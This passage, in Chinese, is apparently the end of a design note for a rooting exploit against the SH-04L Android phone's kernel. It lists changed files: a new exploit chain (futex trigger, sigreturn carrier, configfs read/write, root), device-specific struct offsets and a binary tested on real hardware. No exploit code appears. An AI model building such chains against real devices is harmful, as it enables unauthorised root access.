  把 `--lsp` 接进 `--shell` 默认流程；清理 `lsp.c` 里的诊断打印。

---

## 9. 文件改动

| 文件 | 改动 |
|---|---|
| `exploit/src/core/lsp.c` | **新增**（~1010 行）：整条新链（holder / sigreturn 载体 / 三角 futex / 触发时序 / fops 窗口 / configfs 读写 / root / watchdog） |
| `exploit/src/core/main.c` | 新增 `--lsp` 入口：拟合 slide（`fit_slide_self`）后调 `lsp_chain_run()` |
| `exploit/src/devices/sh04l/target.h` | `CFG_*_OFF` 修正为 SH-04L 实测值 `64/72/80/84`（原为带 lockdep 的 `80/88/96/100`） |
| `exploit/src/devices/offsets.h` | 删掉仓库里不存在的其它设备 `#include`，否则编不过 |
| `bin/lsp_gl_arm64` | 本次真机验证用的 aarch64 可执行文件 |
| `docs/11-lsp-chain.md` | 本文档 |
